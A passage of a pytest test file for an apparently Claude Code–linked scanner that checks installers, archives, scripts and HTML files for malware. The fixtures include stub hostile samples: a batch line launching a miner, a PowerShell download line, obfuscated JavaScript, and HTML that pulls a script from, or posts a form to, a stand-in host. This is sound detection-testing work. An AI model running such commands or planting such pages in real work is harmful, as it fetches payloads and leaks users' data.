    assert "<b>bun.sh</b> one visit" in text and "<b>security.cloudflare" not in text


def test_the_plugin_loads_in_older_versions_of_claude_code():
    root = Path(__file__).parents[1]
    assert "types" not in json.loads((root / ".claude-plugin/plugin.json").read_text("utf-8"))
    assert json.loads((root / "hooks/hooks.json").read_text("utf-8"))["hooks"] == {}
    skill = (root / "skills/whatwillrun/SKILL.md").read_text("utf-8")
    assert '--project "${CLAUDE_SKILL_DIR}" --script' in skill


# A program that carries its files compressed in its own data, as the installers written in Rust do


def zstd(body, checksum=True):
    """A frame that stores its content as it is: enough for a reader, and no library is needed to write it."""
    head = b"\x28\xb5\x2f\xfd" + bytes([0x04 if checksum else 0x00, 0x68])
    pieces = [body[at : at + 100_000] for at in range(0, len(body), 100_000)]
    blocks = b"".join(
        ((len(one) << 3) | (number == len(pieces))).to_bytes(3, "little") + one
        for number, one in enumerate(pieces, 1)
    )
    return head + blocks + (b"\0\0\0\0" if checksum else b"")


def test_a_frame_is_measured_and_a_false_start_is_left_out():
    body = b"abcd" * 60_000
    good = zstd(body)
    data = b"\x90" * 50 + b"\x28\xb5\x2f\xfd\x48\x3b\xf0\x48" + b"\x90" * 9_000 + good + b"tail" * 10
    assert [data[start:end] for start, end in unpack.frames(data)] == [good]
    assert list(unpack.frames(good[:-60_000])) == []  # its end is missing
    assert list(unpack.frames(b"\x28\xb5\x2f\xfd")) == []


def test_the_files_that_an_installer_carries_compressed_are_read(case, tmp_path, monkeypatch):
    seven = files.FileRoute(case, quick=True, web=FakeWeb())._seven()
    if not seven:
        pytest.skip("needs 7-Zip")
    packed = io.BytesIO()
    with tarfile.open(fileobj=packed, mode="w") as archive:
        for name, body in (("app/steal.js", STEALER.encode()), ("app/data.bin", b"\1\2\3\4" * 5_000)):
            told = tarfile.TarInfo(name)
            told.size = len(body)
            archive.addfile(told, io.BytesIO(body))
    frame = zstd(packed.getvalue(), checksum=False)
    (tmp_path / "setup.exe").write_bytes(b"MZ" + b"\0" * 300_000 + frame + b"\0" * 64)
    look(case, tmp_path / "setup.exe")
    assert "app/steal.js" in [one["name"] for one in case.items]
    assert case.verdict.answer == "stop"


# The antivirus of the person is often switched off


def told(live=True, age=0, others=(), known=True):
    return json.dumps({"known": known, "live": live, "age": age, "others": list(others)}).encode()


@pytest.mark.parametrize(("answer", "on", "age"), [
    (told(), True, 0), (told(live=False), False, 0), (told(live=False, others=["Bitdefender"]), True, 0), (told(live=False, known=False), False, 0), (told(live=False, age=65535), False, 65535),
])  # fmt: skip
def test_whether_windows_watches_what_is_opened(monkeypatch, answer, on, age):
    monkeypatch.setattr(system, "watches", lambda: True)
    monkeypatch.setattr(system, "run", lambda *a, **k: runner.Ran(0, answer))
    guard = system.read_guard()
    assert (guard.on, guard.age) == (on, age)


def test_windows_that_says_nothing_of_its_protection_is_not_a_yes(monkeypatch):
    monkeypatch.setattr(system, "watches", lambda: True)
    monkeypatch.setattr(system, "run", lambda *a, **k: runner.Ran(1, b""))
    assert system.read_guard() is None


@pytest.mark.parametrize(("guard", "tone", "word"), [
    (system.Guard(False, "", 0), "odd", "switched off"), (system.Guard(True, "Microsoft Defender", 0), "plain", "only stops what it knows"), (None, "plain", "did not say"),
])  # fmt: skip
def test_a_protection_that_is_off_is_said_and_changes_no_answer(
    case, tmp_path, monkeypatch, guard, tone, word
):
    monkeypatch.setattr(system, "guard", lambda: guard)
    monkeypatch.setattr(system, "watches", lambda: True)
    (tmp_path / "a.txt").write_text("hello")
    look(case, tmp_path / "a.txt")
    step = case.step("guard")
    assert word in step.result and step.tone == tone
    assert case.verdict.answer == "nothing_found", (case.findings, case.gaps)


def test_a_defender_that_is_off_or_old_does_not_pass_for_a_good_answer(case, tmp_path, monkeypatch):
    (tmp_path / "a.txt").write_text("hello")
    monkeypatch.setattr(system, "watches", lambda: True)
    monkeypatch.setattr(system, "defender", lambda: tmp_path / "MpCmdRun.exe")
    monkeypatch.setattr(system, "guard", lambda: system.Guard(False, "", 41))
    look(case, tmp_path / "a.txt")
    assert "41 days" in case.step("antivirus").result
    monkeypatch.setattr(system, "scan", lambda path: ("none", [], runner.Ran(2)))
    other = Case.open("y", "file", "y", "en")
    look(other, tmp_path / "a.txt")
    assert "switched off" in other.step("antivirus").result and other.step("antivirus").state == "unable"


def test_hundreds_of_pieces_that_nobody_can_open_cost_one_call_and_one_line(case, tmp_path, monkeypatch):
    """Every program made with Bun holds five hundred of them: they need a dictionary that only Bun has."""
    route = files.FileRoute(case, quick=True, web=FakeWeb())
    if not route._seven():
        pytest.skip("needs 7-Zip")
    size = 5_000
    broken = b"\x28\xb5\x2f\xfd\x04\x68" + (size << 3 | 2 << 1 | 1).to_bytes(3, "little") + b"\xa5" * size
    good = zstd(STEALER.encode() + b" " * 5_000, checksum=False)
    body = b"MZ" + b"\0" * 300_000 + (broken + b"\0" * 4) * 600 + good + (broken + b"\0" * 4) * 1_500
    (tmp_path / "tool.exe").write_bytes(body)
    calls = []
    real = unpack.run
    monkeypatch.setattr(
        unpack, "run", lambda command, *a, **k: calls.append(command) or real(command, *a, **k)
    )
    route.follow(tmp_path / "tool.exe")
    route.close()
    assert len(calls) <= 4, len(calls)
    about = [gap for gap in case.gaps if "tool.exe" in gap.text and "piece" in gap.text]
    assert len(about) == 1 and about[0].unread and "2100" in about[0].text
    read = [one["name"] for one in case.items if one["size"]]
    assert read == ["tool.exe", "tool-601"] and case.verdict.answer == "stop"  # the only good one was read


def test_the_steps_that_could_have_guaranteed_a_program_show_why_the_answer_is_not_better(case, tmp_path):
    (tmp_path / "tool.exe").write_bytes(b"MZ" + b"\0" * 5_000)
    route = files.FileRoute(case, quick=True, web=FakeWeb())
    route.follow(tmp_path / "tool.exe")
    for id, state, tone in (
        ("signed", "done", "plain"),
        ("virustotal", "done", "plain"),
        ("traces", "done", "good"),
    ):
        case.step(id).state, case.step(id).tone = state, tone
    route.items[0].notes["virustotal"] = "unknown"
    route.unread.add(1)
    route.close()
    assert [case.step(id).tone for id in ("signed", "virustotal", "traces")] == ["odd", "odd", "plain"]
    assert case.step("yara").tone == "good" and case.verdict.answer == "check"


@pytest.mark.parametrize(("state", "count", "tone"), [("clean", 0, "good"), ("doubt", 2, "odd")])
def test_one_or_two_engines_are_worth_a_look(case, tmp_path, monkeypatch, state, count, tone):
    class Engine:
        ready, token = True, "x"

        def look_up(self, print_):
            return Reputation(state, malicious=count, engines=66, sources=3)

    monkeypatch.setattr(files, "engines", lambda web: Engine())
    (tmp_path / "tool.exe").write_bytes(b"MZ" + b"\0" * 5_000)
    look(case, tmp_path / "tool.exe")
    assert case.step("virustotal").tone == tone and f"{count}/66" in case.step("virustotal").result


def test_what_claude_has_to_do_is_on_the_route_from_the_start(case, tmp_path, monkeypatch):
    seen = []
    monkeypatch.setattr(
        system, "scan", lambda path: seen.append(case.step("project").state) or ("clean", [], runner.Ran(0))
    )
    (tmp_path / "a.txt").write_text("hello")
    look(case, tmp_path / "a.txt")
    assert seen == ["waiting"] and case.step("project").state == "yours"


def test_what_a_guaranteed_program_keeps_closed_is_not_an_alarm(case, tmp_path, monkeypatch):
    route = files.FileRoute(case, quick=True, web=FakeWeb())
    if not route._seven():
        pytest.skip("needs 7-Zip")
    broken = b"\x28\xb5\x2f\xfd\x04\x68" + (5_000 << 3 | 5).to_bytes(3, "little") + b"\xa5" * 5_000
    (tmp_path / "tool.exe").write_bytes(b"MZ" + b"\0" * 300_000 + (broken + b"\0" * 8) * 9)
    route.follow(tmp_path / "tool.exe")
    route.vouched[1] = "winget"
    route.close()
    assert not any("piece" in gap.text for gap in case.gaps)


def test_a_content_that_capa_had_no_time_to_read_is_said(case, tmp_path, monkeypatch):
    route = files.FileRoute(case, web=FakeWeb())
    route.items = [
        Item(1, "setup.exe", "windows_program", 50_000_000, "a", str(tmp_path / "a")),
        Item(2, "inner.exe", "windows_program", 5_000_000, "b", str(tmp_path / "b"), parent=1, depth=1),
    ]
    asked = []
    monkeypatch.setattr(route, "_tool", lambda id, step: "C:/capa.exe")
    monkeypatch.setattr(
        files, "run", lambda command, seconds, **k: asked.append(seconds) or runner.Ran(-1, late=True)
    )
    route._capa(case.plan("capa", "read", "?", "capa"))
    route.close()
    assert asked == [files.CONTENT]  # what an installer carries does not hold the person for seven minutes
    assert any("inner.exe" in gap.text and gap.unread for gap in case.gaps)


def test_a_tar_is_not_searched_twice_when_all_its_files_were_taken_out(case, tmp_path, monkeypatch):
    if not files.FileRoute(case, quick=True, web=FakeWeb())._seven():
        pytest.skip("needs 7-Zip")
    with tarfile.open(tmp_path / "a.tar", "w") as archive:
        told = tarfile.TarInfo("steal.js")
        told.size = len(STEALER)
        archive.addfile(told, io.BytesIO(STEALER.encode()))
    look(case, tmp_path / "a.tar")
    assert case.items[0]["notes"]["opened"] == "whole" and case.verdict.answer == "stop"
    assert {one.item for one in case.findings if one.step == "traces"} == {"steal.js"}
    whole = (tmp_path / "a.tar").read_bytes()
    (tmp_path / "cut.tar").write_bytes(whole[:560])  # a part is missing: what is left of it is still searched
    other = Case.open("cut", "file", "cut", "en")
    look(other, tmp_path / "cut.tar")
    assert "opened" not in other.items[0]["notes"]


def _tar(notes=None):
    held = io.BytesIO()
    with tarfile.open(fileobj=held, mode="w", format=tarfile.PAX_FORMAT) as archive:
        one = tarfile.TarInfo("notes/readme.txt")
        one.size, one.mtime, one.pax_headers = 6, 1_700_000_000.5, notes or {}
        archive.addfile(one, io.BytesIO(b"Hello\n"))
    return held.getvalue()


@pytest.mark.parametrize(("data", "whole"), [
    (_tar(), True),
    (_tar({"comment": "0123456789abcdef0123456789abcdef01234567"}), True),  # what git archive writes
    (_tar() + STEALER.encode(), False),  # after the end, where nothing takes it out
    (_tar({"comment": STEALER}), False),  # in its notes
    (_tar().replace(b"Hello\n\0\0\0\0", b"Hello\nevil"), False),  # between two files
    (_tar()[:700], False),
    (_tar()[:600], False),
    (_tar()[:1100], False),
])  # fmt: skip
def test_a_tar_is_put_aside_only_when_it_holds_nothing_besides_its_files(data, whole, tmp_path):
    (tmp_path / "a.tar").write_bytes(data)
    assert unpack.only_files(tmp_path / "a.tar") is whole


# What the first real malware of the weekly check went through


@pytest.mark.parametrize(("name", "text"), [
    ("i", "@echo off\r\nset P=%TEMP%\\x\r\nstart /b %P%\\miner.exe\r\n"), ("25017479f8e88ed002f2", "$c = New-Object Net.WebClient\r\n$c.DownloadFile($u, $p)\r\n"),
    ("93a850aeb1.bin", "var _0x1 = ['a', 'b']; function _0x2(a, b) { return _0x1[a]; }"), ("invoice", "On Error Resume Next\r\nDim a\r\n"),
])  # fmt: skip
def test_a_script_without_the_end_of_its_name_is_still_a_script(case, tmp_path, name, text):
    (tmp_path / name).write_text(text, "utf-8", newline="")
    assert look(case, tmp_path / name).items[0]["kind"] == "script"
    assert case.verdict.answer != "nothing_found"


@pytest.mark.parametrize(("name", "text"), [
    ("notes", "Bring the function of the pump back to normal, then let the water run."), ("howto.md", "Run this:\n\n    export A=1\n"),
])  # fmt: skip
def test_a_text_is_not_a_script(case, tmp_path, name, text):
    (tmp_path / name).write_text(text, "utf-8")
    assert look(case, tmp_path / name).items[0]["kind"] == "text"
    assert case.verdict.answer == "nothing_found"


@pytest.mark.parametrize(("body", "answer"), [
    ("<script src='https://a.example/x.js'></script>", "check"), ("<script>top.location = atob(x)</script>", "check"), ("<p>Hello</p>", "nothing_found"),
    ("<meta http-equiv=\"refresh\" content=\"0; url=https://a.example\">", "check"), ("<form method=post action='https://a.example/p'><input name=mail></form>", "check"),
])  # fmt: skip
def test_a_page_received_as_a_file_that_does_something_is_not_nothing(case, tmp_path, body, answer):
    path = tmp_path / "Rechnung.html"
    path.write_text(f"<!doctype html><html><body>{body}</body></html>", "utf-8")
    assert look(case, path).verdict.answer == answer


def test_the_tools_do_not_get_the_modules_of_powershell_7(monkeypatch):
    monkeypatch.setenv("PSModulePath", "somewhere")
    ran = runner.run([sys.executable, "-c", "import os; print([n for n in os.environ if n.upper() == 'PSMODULEPATH'])"], 60)  # fmt: skip
    assert ran.text.strip() == "[]"


@pytest.mark.skipif(sys.platform != "win32", reason="only Windows checks these signatures")
def test_a_signature_is_checked_from_powershell_7_too(tmp_path, monkeypatch):
    """Its modules came first, Windows answered nothing, and every program became a program without a signature."""
    fake = tmp_path / "Modules" / "Microsoft.PowerShell.Security"
    fake.mkdir(parents=True)
    (fake / "Microsoft.PowerShell.Security.psd1").write_text("@{ ModuleVersion = '7.0.0.0'; PowerShellVersion = '7.0'; CmdletsToExport = 'Get-AuthenticodeSignature' }")  # fmt: skip
    monkeypatch.setenv("PSModulePath", f"{fake.parent};{os.environ.get('PSMODULEPATH', '')}")
    windows = Path(os.environ["SYSTEMROOT"]) / "System32" / "notepad.exe"
    assert system.signatures([windows], tmp_path)[str(windows)]["status"] == "Valid"


def test_a_thousand_small_archives_keep_their_order(case, tmp_path):
    """They are opened several at a time, and this must not be seen."""
    route = files.FileRoute(case, quick=True, web=FakeWeb())
    if not route._seven():
        pytest.skip("needs 7-Zip")
    with zipfile.ZipFile(tmp_path / "all.zip", "w") as whole:
        for number in range(30):
            held = io.BytesIO()
            with zipfile.ZipFile(held, "w") as one:
                one.writestr(f"file-{number}.txt", str(number) * 50)
            whole.writestr(f"{number:02}.zip", held.getvalue())
    route.items = [unpack.describe(1, tmp_path / "all.zip", "all.zip")]
    route._open(case.plan("open", "open", "", ""))
    assert [one.number for one in route.items] == list(range(1, 62))
    assert [one.name for one in route.items[1:31]] == [f"{number:02}.zip" for number in range(30)]
    assert [(one.name, one.parent) for one in route.items[31:]] == [
        (f"file-{n}.txt", n + 2) for n in range(30)
    ]
    assert not case.gaps
